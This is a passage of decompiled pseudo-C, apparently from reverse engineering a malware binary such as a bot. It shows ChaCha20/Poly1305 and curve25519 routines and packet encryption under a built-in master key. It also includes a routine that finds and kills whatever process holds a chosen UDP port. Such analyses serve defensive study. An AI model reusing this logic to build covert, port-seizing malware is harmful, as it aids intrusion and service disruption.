    } while (param_3 + 0x20 != piVar7);
    iVar6 = iVar6 + 1;
    piVar4 = piVar4 + 2;
  } while (iVar6 != 0x10);
  piVar4 = piVar3;
  do {
    piVar5 = piVar4 + 2;
    uVar10 = piVar4[1] + (int)((ulonglong)(uint)piVar4[0x21] * 0x26);
    *piVar4 = (uint)(uVar10 < (uint)piVar4[1]) +
              *piVar4 + piVar4[0x20] * 0x26 + (int)((ulonglong)(uint)piVar4[0x21] * 0x26 >> 0x20);
    piVar4[1] = uVar10;
    piVar4 = piVar5;
  } while (piVar3 + 0x1e != piVar5);
  (*(code *)PTR_memcpy_0008ffd4)(param_1,piVar3,0x80);
  car25519(param_1);
  car25519();
  return;
}

// ---- fill_random_bytes @ 0001ad80 ----

void fill_random_bytes(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_open_0008fec4)(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a38,0);
  if (-1 < iVar1) {
    (*(code *)PTR_read_0008ffb4)(iVar1,param_1,param_2);
    (*(code *)PTR_close_0008fecc)(iVar1);
    return;
  }
  return;
}

// ---- chacha20_crypt @ 0001ae08 ----

void chacha20_crypt(byte *param_1,byte *param_2,int param_3,int param_4,uint param_5)

{
  int *piVar1;
  int iVar2;
  byte *pbVar3;
  byte *pbVar4;
  uint uVar5;
  int *piVar6;
  int iVar7;
  uint uVar8;
  undefined1 *puVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  undefined1 *puVar12;
  undefined1 *puVar13;
  undefined1 *puVar14;
  undefined1 *puVar15;
  uint uVar16;
  undefined1 *puVar17;
  int local_f8;
  undefined1 auStack_f4 [4];
  undefined1 auStack_f0 [4];
  undefined1 auStack_ec [4];
  undefined1 auStack_e8 [4];
  undefined1 auStack_e4 [4];
  undefined1 auStack_e0 [4];
  undefined1 auStack_dc [4];
  undefined1 auStack_d8 [4];
  undefined1 auStack_d4 [4];
  undefined1 auStack_d0 [4];
  undefined1 auStack_cc [4];
  undefined1 auStack_c8 [4];
  undefined1 auStack_c4 [4];
  undefined1 auStack_c0 [4];
  undefined1 auStack_bc [4];
  byte local_b8 [64];
  int local_78 [16];
  int local_38;
  int local_34;
  undefined1 *local_30;
  undefined1 *local_2c;
  
  local_34 = 0x61707865;
  for (uVar16 = 0; uVar16 < param_5; uVar16 = uVar16 + 0x40) {
    local_78[0] = local_34;
    local_78[1] = 0x3320646e;
    local_78[2] = 0x79622d32;
    local_78[3] = 0x6b206574;
    pbVar4 = param_1;
    piVar6 = local_78;
    do {
      pbVar3 = pbVar4 + 4;
      piVar6[4] = (uint)pbVar4[1] << 8 | (uint)pbVar4[2] << 0x10 | (uint)*pbVar4 |
                  (uint)pbVar4[3] << 0x18;
      pbVar4 = pbVar3;
      piVar6 = piVar6 + 1;
    } while (param_1 + 0x20 != pbVar3);
    local_38 = param_3 + 1;
    piVar6 = &local_f8;
    local_78[0xd] =
         (uint)param_2[1] << 8 | (uint)param_2[2] << 0x10 | (uint)*param_2 |
         (uint)param_2[3] << 0x18;
    local_78[0xe] =
         (uint)param_2[5] << 8 | (uint)param_2[6] << 0x10 | (uint)param_2[4] |
         (uint)param_2[7] << 0x18;
    local_78[0xf] =
         (uint)param_2[9] << 8 | (uint)param_2[10] << 0x10 | (uint)param_2[8] |
         (uint)param_2[0xb] << 0x18;
    local_78[0xc] = param_3;
    (*(code *)PTR_memcpy_0008ffd4)(piVar6,local_78,0x40);
    iVar7 = 10;
    do {
      chacha20_quarter_round(piVar6,auStack_e8,auStack_d8,auStack_c8);
      puVar14 = auStack_c4;
      local_2c = auStack_e4;
      puVar10 = auStack_d4;
      puVar15 = auStack_f4;
      puVar11 = auStack_c0;
      puVar17 = auStack_e0;
      puVar12 = auStack_f0;
      chacha20_quarter_round(puVar15,local_2c,puVar10,puVar14);
      local_30 = auStack_d0;
      puVar13 = auStack_dc;
      puVar9 = auStack_ec;
      chacha20_quarter_round(puVar12,puVar17,local_30,puVar11);
      chacha20_quarter_round(puVar9,puVar13,auStack_cc,auStack_bc);
      chacha20_quarter_round(piVar6,local_2c,local_30);
      chacha20_quarter_round(puVar15,puVar17,auStack_cc,auStack_c8);
      iVar7 = iVar7 + -1;
      chacha20_quarter_round(puVar12,puVar13,auStack_d8,puVar14);
      chacha20_quarter_round(puVar9,auStack_e8,puVar10,puVar11);
    } while (iVar7 != 0);
    iVar7 = 0;
    pbVar4 = local_b8;
    do {
      piVar1 = (int *)((int)local_78 + iVar7);
      iVar7 = iVar7 + 4;
      iVar2 = *piVar1 + *piVar6;
      *piVar6 = iVar2;
      *pbVar4 = (byte)iVar2;
      pbVar4[1] = (byte)((uint)iVar2 >> 8);
      pbVar4[2] = (byte)((uint)iVar2 >> 0x10);
      pbVar4[3] = (byte)((uint)iVar2 >> 0x18);
      piVar6 = piVar6 + 1;
      pbVar4 = pbVar4 + 4;
    } while (iVar7 != 0x40);
    uVar5 = param_5 - uVar16;
    if (0x40 < uVar5) {
      uVar5 = 0x40;
    }
    pbVar4 = (byte *)(param_4 + uVar16);
    uVar8 = 0;
    do {
      pbVar3 = local_b8 + uVar8;
      uVar8 = uVar8 + 1;
      *pbVar4 = *pbVar3 ^ *pbVar4;
      pbVar4 = pbVar4 + 1;
    } while (uVar5 != uVar8);
    param_3 = local_38;
  }
  wipe_memory(local_78,0x40);
  wipe_memory(local_b8,0x40);
  return;
}

// ---- poly1305_auth @ 0001b184 ----

void poly1305_auth(undefined1 *param_1,int param_2,uint param_3,byte *param_4)

{
  uint uVar1;
  longlong lVar2;
  undefined4 uVar3;
  undefined1 *puVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int local_res4;
  undefined1 uStack_e0;
  byte local_df;
  byte local_de;
  byte local_dd;
  uint local_dc;
  byte local_d8;
  byte local_d7;
  byte local_d6;
  byte local_d5;
  byte local_d4;
  byte local_d3;
  byte local_d2;
  byte local_d1;
  uint local_58;
  uint local_54;
  uint local_50;
  undefined4 local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  
  uVar15 = (uint)param_4[1] << 8 | (uint)param_4[2] << 0x10 | (uint)*param_4 |
           (param_4[3] & 0xf) << 0x18;
  uVar16 = (uint)param_4[7] << 4 | (uint)(param_4[6] >> 4) | (uint)param_4[8] << 0xc |
           (uint)param_4[9] << 0x14;
  uVar14 = ((uint)param_4[4] << 6 | (uint)(param_4[3] >> 2) | (uint)param_4[5] << 0xe |
           (uint)param_4[6] << 0x16) & 0xffffffc;
  local_30 = (uint)param_4[10] << 2 | (uint)param_4[0xb] << 10 | (uint)param_4[0xc] << 0x12;
  local_58 = (uint)param_4[0xe] << 8 | (uint)param_4[0xf] << 0x10 | (uint)param_4[0xd];
  local_44 = uVar14 * 5;
  local_48 = uVar16 * 5;
  local_54 = local_30 * 5;
  uVar1 = local_58 * 5;
  local_34 = 0;
  local_38 = 0;
  local_3c = 0;
  local_40 = 0;
  local_50 = 0;
  puVar4 = &uStack_e0;
  local_res4 = param_2;
  for (; param_3 != 0; param_3 = param_3 - uVar6) {
    uVar6 = param_3;
    if (0x10 < param_3) {
      uVar6 = 0x10;
    }
    uVar3 = (*(code *)PTR_memset_0008fea8)(puVar4,0,0x88);
    puVar4 = (undefined1 *)(*(code *)PTR_memcpy_0008ffd4)(uVar3,local_res4,uVar6);
    puVar4[uVar6] = 1;
    local_50 = ((uint)local_df << 8 | (uint)local_de << 0x10 | local_dc | (uint)local_dd << 0x18) +
               local_50;
    local_40 = ((local_dc >> 0x10 & 0xff) << 8 | (local_dc >> 8 & 0xff) << 0x10 | local_dc >> 0x18 |
               local_dc << 0x18) + local_40;
    uVar11 = ((uint)local_d3 << 8 | (uint)local_d2 << 0x10 | (uint)local_d4 | (uint)local_d1 << 0x18
             ) + local_38;
    uVar10 = ((uint)local_d7 << 8 | (uint)local_d6 << 0x10 | (uint)local_d8 | (uint)local_d5 << 0x18
             ) + local_3c;
    local_34 = (param_3 < 0x10 ^ 1) + local_34;
    lVar2 = (ulonglong)local_50 * (ulonglong)uVar15 + (ulonglong)local_40 * (ulonglong)uVar1 +
            (ulonglong)uVar11 * (ulonglong)local_48 + (ulonglong)uVar10 * (ulonglong)local_54 +
            (ulonglong)local_34 * (ulonglong)local_44;
    uVar8 = (uint)lVar2;
    local_4c = (undefined4)((ulonglong)local_50 * (ulonglong)local_30);
    lVar2 = (ulonglong)local_50 * (ulonglong)uVar14 + (ulonglong)uVar15 * (ulonglong)local_40 +
            (ulonglong)uVar11 * (ulonglong)local_54 + (ulonglong)uVar1 * (ulonglong)uVar10 +
            (ulonglong)local_48 * (ulonglong)local_34 +
            (ulonglong)((int)((ulonglong)lVar2 >> 0x20) << 6 | uVar8 >> 0x1a);
    uVar9 = (uint)lVar2;
    lVar2 = (ulonglong)local_50 * (ulonglong)uVar16 + (ulonglong)local_40 * (ulonglong)uVar14 +
            (ulonglong)uVar1 * (ulonglong)uVar11 + (ulonglong)uVar15 * (ulonglong)uVar10 +
            (ulonglong)local_54 * (ulonglong)local_34 +
            (ulonglong)((int)((ulonglong)lVar2 >> 0x20) * 0x40 | uVar9 >> 0x1a);
    uVar7 = (uint)lVar2;
    local_3c = uVar7 & 0x3ffffff;
    lVar2 = (ulonglong)uVar10 * (ulonglong)uVar14 +
            (ulonglong)uVar15 * (ulonglong)uVar11 +
            (ulonglong)local_40 * (ulonglong)uVar16 + (ulonglong)local_50 * (ulonglong)local_30 +
            (ulonglong)uVar1 * (ulonglong)local_34 +
            (ulonglong)((int)((ulonglong)lVar2 >> 0x20) * 0x40 | uVar7 >> 0x1a);
    uVar7 = (uint)lVar2;
    local_38 = uVar7 & 0x3ffffff;
    lVar2 = (ulonglong)local_50 * (ulonglong)local_58 + (ulonglong)local_40 * (ulonglong)local_30 +
            (ulonglong)uVar11 * (ulonglong)uVar14 + (ulonglong)uVar10 * (ulonglong)uVar16 +
            (ulonglong)uVar15 * (ulonglong)local_34 +
            (ulonglong)((int)((ulonglong)lVar2 >> 0x20) * 0x40 | uVar7 >> 0x1a);
    uVar10 = (uint)lVar2;
    local_34 = uVar10 & 0x3ffffff;
    uVar10 = ((int)((ulonglong)lVar2 >> 0x20) * 0x40 | uVar10 >> 0x1a) * 5 + (uVar8 & 0x3ffffff);
    local_50 = uVar10 & 0x3ffffff;
    local_40 = (uVar10 >> 0x1a) + (uVar9 & 0x3ffffff);
    local_res4 = local_res4 + uVar6;
  }
  local_3c = (local_40 >> 0x1a) + local_3c;
  uVar11 = local_3c & 0x3ffffff;
  local_38 = (local_3c >> 0x1a) + local_38;
  uVar10 = local_38 & 0x3ffffff;
  local_34 = (local_38 >> 0x1a) + local_34;
  uVar12 = local_34 & 0x3ffffff;
  local_50 = (local_34 >> 0x1a) * 5 + local_50;
  uVar13 = local_50 & 0x3ffffff;
  uVar9 = uVar13 + 5;
  uVar16 = (local_50 >> 0x1a) + (local_40 & 0x3ffffff);
  uVar6 = (uVar9 >> 0x1a) + uVar16;
  uVar14 = (uVar6 >> 0x1a) + uVar11;
  uVar15 = (uVar14 >> 0x1a) + uVar10;
  uVar7 = (uVar15 >> 0x1a) + uVar12 + 0xfc000000;
  uVar1 = (int)uVar7 >> 0x1f;
  uVar8 = 0xffffffff - uVar1;
  uVar6 = uVar6 & uVar8 & 0x3ffffff | uVar1 & uVar16;
  uVar14 = uVar14 & uVar8 & 0x3ffffff | uVar1 & uVar11;
  uVar16 = uVar15 & uVar8 & 0x3ffffff | uVar1 & uVar10;
  uVar10 = uVar6 << 0x1a | uVar9 & uVar8 & 0x3ffffff | uVar1 & uVar13;
  uVar11 = ((uint)param_4[0x11] << 8 | (uint)param_4[0x12] << 0x10 | (uint)param_4[0x10] |
           (uint)param_4[0x13] << 0x18) + uVar10;
  uVar9 = (uint)param_4[0x15] << 8 | (uint)param_4[0x16] << 0x10 | (uint)param_4[0x14] |
          (uint)param_4[0x17] << 0x18;
  uVar15 = uVar9 + (uVar14 << 0x14 | uVar6 >> 6);
  uVar13 = uVar15 + (uVar11 < uVar10);
  uVar10 = (uint)param_4[0x19] << 8 | (uint)param_4[0x1a] << 0x10 | (uint)param_4[0x18] |
           (uint)param_4[0x1b] << 0x18;
  uVar6 = uVar10 + (uVar16 << 0xe | uVar14 >> 0xc);
  uVar14 = uVar6 + (uint)(uVar13 < uVar15) + (uint)(uVar15 < uVar9);
  iVar5 = ((uint)param_4[0x1d] << 8 | (uint)param_4[0x1e] << 0x10 | (uint)param_4[0x1c] |
          (uint)param_4[0x1f] << 0x18) + ((uVar7 & uVar8 | uVar1 & uVar12) << 8 | uVar16 >> 0x12) +
          (uint)(uVar14 < uVar6) + (uint)(uVar6 < uVar10);
  param_1[1] = (char)(uVar11 >> 8);
  param_1[2] = (char)(uVar11 >> 0x10);
  param_1[5] = (char)(uVar13 >> 8);
  param_1[6] = (char)(uVar13 >> 0x10);
  param_1[8] = (char)uVar14;
  param_1[9] = (char)(uVar14 >> 8);
  param_1[0xb] = (char)(uVar14 >> 0x18);
  *param_1 = (char)uVar11;
  param_1[4] = (char)uVar13;
  param_1[0xc] = (char)iVar5;
  param_1[0xd] = (char)((uint)iVar5 >> 8);
  param_1[3] = (char)(uVar11 >> 0x18);
  param_1[7] = (char)(uVar13 >> 0x18);
  param_1[10] = (char)(uVar14 >> 0x10);
  param_1[0xe] = (char)((uint)iVar5 >> 0x10);
  param_1[0xf] = (char)((uint)iVar5 >> 0x18);
  return;
}

// ---- curve25519_dharith @ 0001ba40 ----

void curve25519_dharith(undefined4 param_1,undefined1 *param_2,byte *param_3)

{
  byte *pbVar1;
  int iVar2;
  int *piVar3;
  undefined1 *puVar4;
  undefined1 *puVar5;
  uint *puVar6;
  int *piVar7;
  uint uVar8;
  int *piVar9;
  byte *pbVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  uint uVar17;
  int local_4e8 [31];
  int local_46c;
  int local_468 [28];
  undefined4 local_3f8;
  uint local_3f4;
  undefined4 local_3f0;
  uint local_3ec;
  undefined1 auStack_3e8 [128];
  undefined1 auStack_368 [128];
  undefined4 local_2e8;
  undefined4 local_2e4;
  undefined1 auStack_2e0 [120];
  undefined1 auStack_268 [128];
  undefined1 auStack_1e8 [128];
  undefined4 local_168;
  undefined4 local_164;
  undefined1 auStack_160 [120];
  uint local_e8 [30];
  undefined4 local_70;
  uint local_6c;
  byte local_68 [31];
  byte local_49;
  code *local_48;
  code *local_44;
  code *local_40;
  byte *local_3c;
  undefined *local_38;
  undefined1 *local_34;
  uint local_30;
  
  local_3c = local_68;
  (*(code *)PTR_memcpy_0008ffd4)(local_3c,param_1,0x20);
  local_68[0] = local_68[0] & 0xf8;
  local_49 = local_49 & 0x7f | 0x40;
  pbVar10 = param_3 + 0x20;
  puVar6 = local_e8;
  do {
    pbVar1 = param_3 + 1;
    uVar8 = (uint)*pbVar1 * 0x100 + (uint)*param_3;
    param_3 = param_3 + 2;
    *puVar6 = (uint)(uVar8 < (uint)*pbVar1 * 0x100);
    puVar6[1] = uVar8;
    puVar6 = puVar6 + 2;
  } while (param_3 != pbVar10);
  local_6c = local_6c & 0x7fff;
  local_70 = 0;
  (*(code *)PTR_memcpy_0008ffd4)(auStack_1e8,local_e8,0x80);
  (*(code *)PTR_memset_0008fea8)(auStack_268,0,0x80);
  (*(code *)PTR_memset_0008fea8)(auStack_160,0,0x78);
  (*(code *)PTR_memset_0008fea8)(auStack_2e0,0,0x78);
  local_2e8 = 0;
  local_168 = 0;
  local_48 = (code *)(PTR_LAB_0008feb0 + -0x5508);
  local_44 = (code *)(PTR_LAB_0008feb0 + -0x54a0);
  local_40 = (code *)(PTR_LAB_0008feb0 + -0x5454);
  local_2e4 = 1;
  local_164 = 1;
  uVar8 = 0xfe;
  piVar7 = local_4e8;
  local_38 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a28;
  iVar2 = 0x1f;
  do {
    uVar17 = (int)(uint)local_68[iVar2] >> (uVar8 & 7) & 1;
    local_30 = uVar8;
    (*local_48)(&local_168,auStack_1e8,uVar17);
    (*local_48)(auStack_268,&local_2e8,uVar17);
    (*local_44)(auStack_368,&local_168,auStack_268);
    (*local_40)(&local_168);
    (*local_44)(auStack_268,auStack_1e8,&local_2e8);
    (*local_40)(auStack_1e8);
    M(&local_2e8,auStack_368,auStack_368);
    local_34 = auStack_3e8;
    M(local_34,&local_168,&local_168);
    M(&local_168,auStack_268,&local_168);
    M(auStack_268,auStack_1e8,auStack_368);
    (*local_44)(auStack_368,&local_168,auStack_268);
    (*local_40)(&local_168);
    M(auStack_1e8);
    (*local_40)(auStack_268,&local_2e8,local_34);
    M(&local_168,auStack_268,local_38);
    (*local_44)(&local_168,&local_168,&local_2e8);
    M(auStack_268,auStack_268,&local_168);
    M(&local_168,&local_2e8,local_34);
    M(&local_2e8,auStack_1e8,local_e8);
    M(auStack_1e8,auStack_368,auStack_368);
    (*local_48)(&local_168,auStack_1e8,uVar17);
    (*local_48)(auStack_268,&local_2e8,uVar17);
    uVar8 = local_30 - 1;
    iVar2 = (int)uVar8 >> 3;
  } while (uVar8 != 0xffffffff);
  uVar8 = 0xfb;
  (*(code *)PTR_memcpy_0008ffd4)(piVar7,auStack_268,0x80);
  do {
    M(piVar7,piVar7,piVar7);
    if ((uVar8 & 0xfffffffd) != 0) {
      M(piVar7,piVar7,auStack_268);
    }
    uVar8 = uVar8 - 1;
  } while (uVar8 != 0xfffffffd);
  (*(code *)PTR_memcpy_0008ffd4)(auStack_268,piVar7,0x80);
  M(&local_168,&local_168,auStack_268);
  (*(code *)PTR_memcpy_0008ffd4)(piVar7,&local_168,0x80);
  car25519(piVar7);
  car25519();
  car25519();
  iVar16 = -0xffed;
  iVar14 = 2;
  iVar2 = -0xffff;
  iVar15 = 0x78;
  iVar13 = 1;
  while( true ) {
    local_468[0] = (uint)((uint)(local_4e8[1] + iVar16) < (uint)local_4e8[1]) + local_4e8[0] + -1;
    local_468[1] = local_4e8[1] + iVar16;
    iVar12 = 8;
    piVar3 = local_468;
    do {
      piVar9 = (int *)((int)piVar7 + iVar12);
      uVar8 = *(uint *)((int)local_4e8 + iVar12 + 4);
      uVar11 = uVar8 + iVar2;
      uVar17 = uVar11 - ((uint)piVar3[1] >> 0x10 & 1);
      iVar12 = iVar12 + 8;
      piVar3[2] = ((uint)(uVar11 < uVar8) + *piVar9 + -1) - (uint)(uVar11 < uVar17);
      piVar3[3] = uVar17;
      *piVar3 = 0;
      piVar3[1] = piVar3[1] & 0xffff;
      piVar3 = piVar3 + 2;
    } while (iVar12 != iVar15);
    uVar8 = (local_46c + -0x7fff) - (local_3f4 >> 0x10 & 1);
    local_3f4 = local_3f4 & 0xffff;
    local_3ec = uVar8 & 0xffff;
    local_3f8 = 0;
    local_3f0 = 0;
    (*local_48)(piVar7,local_468,iVar13 - (uVar8 >> 0x10 & 1));
    if (iVar14 == iVar13) break;
    iVar14 = 1;
  }
  puVar4 = param_2;
  do {
    iVar2 = piVar7[1];
    puVar5 = puVar4 + 2;
    *puVar4 = (char)iVar2;
    puVar4[1] = (char)((uint)iVar2 >> 8);
    piVar7 = piVar7 + 2;
    puVar4 = puVar5;
  } while (puVar5 != param_2 + 0x20);
  wipe_memory(local_3c,0x20);
  return;
}

// ---- crypto_send_packet_session @ 0001bfec ----

int crypto_send_packet_session(undefined4 param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  undefined1 *puVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  code *pcVar6;
  undefined1 auStack_1098 [4096];
  undefined4 local_98;
  undefined4 local_94;
  undefined4 local_90;
  ushort local_8c;
  undefined1 local_8a;
  undefined1 local_89;
  byte local_88;
  undefined1 local_87;
  undefined1 auStack_86 [18];
  undefined1 auStack_74 [32];
  undefined1 auStack_54 [16];
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  byte local_38 [8];
  code *local_30;
  code *local_2c;
  
  fill_random_bytes(&local_44,0xc);
  local_38[0] = 0;
  fill_random_bytes(local_38,1);
  uVar4 = (uint)local_38[0];
  local_38[0] = (byte)(uVar4 & 0x3f);
  (*(code *)PTR_memset_0008fea8)(auStack_74,0,0x20);
  pcVar6 = (code *)PTR_chacha20_crypt_0008ffd8;
  chacha20_crypt(param_4,&local_44,0,auStack_74,0x20);
  uVar4 = (uVar4 & 0x3f) + param_3;
  local_30 = (code *)(PTR_LAB_0008feb0 + -0x5718);
  puVar1 = auStack_1098;
  local_2c = pcVar6;
  if ((0x1000 < uVar4) &&
     (puVar1 = (undefined1 *)(*(code *)PTR_malloc_0008ffdc)(uVar4), puVar1 == (undefined1 *)0x0)) {
    (*local_30)(auStack_74,0x20);
    return -1;
  }
  (*(code *)PTR_memcpy_0008ffd4)(puVar1,param_2,param_3);
  if (local_38[0] != 0) {
    fill_random_bytes(puVar1 + param_3);
  }
  (*local_2c)(param_4,&local_44,1,puVar1,uVar4);
  poly1305_auth(auStack_54,puVar1,uVar4,auStack_74);
  local_98 = local_44;
  local_94 = local_40;
  local_90 = local_3c;
  local_8c = (ushort)(param_3 << 8) | (ushort)((uint)param_3 >> 8) & 0xff;
  local_8a = (undefined1)((uint)param_3 >> 0x10);
  local_89 = (undefined1)((uint)param_3 >> 0x18);
  local_88 = local_38[0];
  local_87 = 0;
  (*(code *)PTR_memcpy_0008ffd4)(auStack_86,auStack_54,0x10);
  iVar2 = (*(code *)PTR_write_0008ffc4)(param_1,&local_98,0x22);
  iVar5 = -1;
  if (iVar2 == 0x22) {
    uVar3 = (*(code *)PTR_write_0008ffc4)(param_1,puVar1,uVar4);
    iVar5 = -(uint)(uVar4 != uVar3);
  }
  if (auStack_1098 != puVar1) {
    (*(code *)PTR_free_0008ffe4)(puVar1);
  }
  (*local_30)(auStack_74,0x20);
  return iVar5;
}

// ---- crypto_recv_packet_session @ 0001c288 ----

undefined4
crypto_recv_packet_session
          (undefined4 param_1,undefined4 param_2,uint param_3,uint *param_4,undefined4 param_5)

{
  int iVar1;
  undefined1 *puVar2;
  byte *pbVar3;
  byte *pbVar4;
  uint uVar5;
  byte bVar6;
  uint uVar7;
  uint uVar8;
  undefined1 auStack_10a8 [4096];
  undefined4 local_a8;
  undefined4 local_a4;
  undefined4 local_a0;
  byte local_9c;
  byte local_9b;
  byte local_9a;
  byte local_99;
  byte local_98;
  undefined1 auStack_96 [18];
  undefined1 auStack_84 [32];
  undefined1 local_64 [16];
  byte local_54 [16];
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 *local_38;
  undefined *local_34;
  undefined4 *local_30;
  
  uVar5 = 0;
  do {
    iVar1 = (*(code *)PTR_read_0008ffb4)(param_1,(int)&local_a8 + uVar5,0x22 - uVar5);
    uVar5 = uVar5 + iVar1;
    if (iVar1 < 1) {
      return 0xffffffff;
    }
  } while (uVar5 < 0x22);
  local_44 = local_a8;
  local_40 = local_a4;
  local_3c = local_a0;
  uVar5 = (uint)local_9b << 8 | (uint)local_9a << 0x10 | (uint)local_9c | (uint)local_99 << 0x18;
  uVar7 = local_98 + uVar5;
  if ((uVar5 <= param_3) && (uVar7 <= param_3 + 0x80)) {
    (*(code *)PTR_memcpy_0008ffd4)(local_54,auStack_96,0x10);
    puVar2 = auStack_10a8;
    if ((uVar7 < 0x1001) ||
       (puVar2 = (undefined1 *)(*(code *)PTR_malloc_0008ffdc)(uVar7), puVar2 != (undefined1 *)0x0))
    {
      uVar8 = 0;
      do {
        if (uVar7 <= uVar8) {
          (*(code *)PTR_memset_0008fea8)(auStack_84,0,0x20);
          local_30 = &local_44;
          local_34 = PTR_chacha20_crypt_0008ffd8;
          chacha20_crypt(param_5,local_30,0,auStack_84,0x20);
          local_38 = local_64;
          poly1305_auth(local_38,puVar2,uVar7,auStack_84);
          iVar1 = 0;
          bVar6 = 0;
          do {
            pbVar3 = local_54 + iVar1;
            pbVar4 = local_38 + iVar1;
            iVar1 = iVar1 + 1;
            bVar6 = bVar6 | *pbVar3 ^ *pbVar4;
          } while (iVar1 != 0x10);
          if (bVar6 != 0) {
            if (auStack_10a8 != puVar2) {
              (*(code *)PTR_free_0008ffe4)(puVar2,0x20);
            }
            wipe_memory(auStack_84,0x20);
            return 0xffffffff;
          }
          local_38 = auStack_10a8;
          chacha20_crypt(param_5,local_30,1,puVar2,uVar7);
          (*(code *)PTR_memcpy_0008ffd4)(param_2,puVar2,uVar5);
          *param_4 = uVar5;
          if (local_38 != puVar2) {
            (*(code *)PTR_free_0008ffe4)(puVar2);
          }
          wipe_memory(auStack_84,0x20);
          return 0;
        }
        iVar1 = (*(code *)PTR_read_0008ffb4)(param_1,puVar2 + uVar8,uVar7 - uVar8);
        uVar8 = uVar8 + iVar1;
      } while (0 < iVar1);
      if (auStack_10a8 != puVar2) {
        (*(code *)PTR_free_0008ffe4)(puVar2);
        return 0xffffffff;
      }
    }
  }
  return 0xffffffff;
}

// ---- crypto_send_packet @ 0001c5a0 ----

void crypto_send_packet(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined1 auStack_28 [32];
  
  get_master_key(auStack_28);
  crypto_send_packet_session(param_1,param_2,param_3,auStack_28);
  wipe_memory(auStack_28,0x20);
  return;
}

// ---- crypto_recv_packet @ 0001c624 ----

void crypto_recv_packet(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 auStack_28 [32];
  
  get_master_key(auStack_28);
  crypto_recv_packet_session(param_1,param_2,param_3,param_4,auStack_28);
  wipe_memory(auStack_28,0x20);
  return;
}

// ---- evict_udp_port_holders @ 0001c6b0 ----

void evict_udp_port_holders(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 auStack_3f0 [512];
  undefined1 auStack_1f0 [128];
  undefined1 auStack_170 [96];
  undefined1 auStack_110 [64];
  undefined1 auStack_d0 [64];
  undefined4 local_90;
  undefined1 auStack_8c [60];
  undefined1 auStack_50 [16];
  int local_40 [2];
  undefined1 *local_38;
  undefined *local_34;
  undefined *local_30;
  
  iVar1 = (*(code *)PTR_fopen64_0008fff0)
                    (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2968,
                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21e4);
  if (iVar1 != 0) {
    local_38 = auStack_50;
    (*(code *)PTR_snprintf_0008feec)
              (local_38,0x10,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2958,param_1);
    iVar2 = (*(code *)PTR_fgets_unlocked_0008fff4)(auStack_3f0,0x200,iVar1);
    if (iVar2 != 0) {
      local_34 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2910;
      local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2904;
      while( true ) {
        iVar2 = (*(code *)PTR_fgets_unlocked_0008fff4)(auStack_3f0,0x200,iVar1);
        if (iVar2 == 0) break;
        local_90 = 0;
        (*(code *)PTR_memset_0008fea8)(auStack_8c,0,0x3c);
        local_40[0] = 0;
        iVar2 = (*(code *)PTR_sscanf_0008ff4c)
                          (auStack_3f0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2950,
                           &local_90,local_40);
        if (iVar2 == 2) {
          iVar2 = (*(code *)PTR_strstr_0008ff98)(&local_90,local_38);
          if (iVar2 != 0) {
            if (local_40[0] != 0) {
              (*(code *)PTR_snprintf_0008feec)
                        (auStack_d0,0x40,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2924);
              iVar2 = (*(code *)PTR_opendir_0008fffc)
                                (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
              if (iVar2 != 0) {
                while( true ) {
                  iVar3 = (*(code *)PTR_readdir64_00090000)(iVar2);
                  if (iVar3 == 0) break;
                  if ((byte)(*(char *)(iVar3 + 0x13) - 0x30U) < 10) {
                    iVar3 = (*(code *)PTR_atoi_0008ff8c)(iVar3 + 0x13);
                    if (1 < iVar3) {
                      iVar4 = (*(code *)PTR_getpid_0008fed8)();
                      if (iVar4 != iVar3) {
                        (*(code *)PTR_snprintf_0008feec)(auStack_110,0x40,local_34,iVar3);
                        iVar4 = (*(code *)PTR_opendir_0008fffc)(auStack_110);
                        if (iVar4 != 0) {
                          do {
                            do {
                              do {
                                iVar5 = (*(code *)PTR_readdir64_00090000)(iVar4);
                                if (iVar5 == 0) goto LAB_0001ca10;
                              } while (*(char *)(iVar5 + 0x13) == '.');
                              (*(code *)PTR_snprintf_0008feec)
                                        (auStack_170,0x60,local_30,auStack_110,iVar5 + 0x13);
                              iVar5 = (*(code *)PTR_readlink_0008ff90)(auStack_170,auStack_1f0,0x7f)
                              ;
                            } while (iVar5 < 1);
                            auStack_1f0[iVar5] = 0;
                            iVar5 = (*(code *)PTR_strcmp_0008ff1c)(auStack_1f0,auStack_d0);
                          } while (iVar5 != 0);
                          (*(code *)PTR_kill_0008ff50)(iVar3,9);
LAB_0001ca10:
                          (*(code *)PTR_closedir_00090004)(iVar4);
                        }
                      }
                    }
                  }
                }
                (*(code *)PTR_closedir_00090004)(iVar2);
              }
            }
          }
        }
      }
    }
    (*(code *)PTR_fclose_0008fff8)(iVar1);
  }
  return;
}

// ---- util_run_tool @ 0001ca2c ----

int util_run_tool(undefined4 *param_1)

{
  int iVar1;
  uint local_10 [3];
  
  iVar1 = (*(code *)PTR_fork_0008feb4)();
  if (iVar1 == 0) {
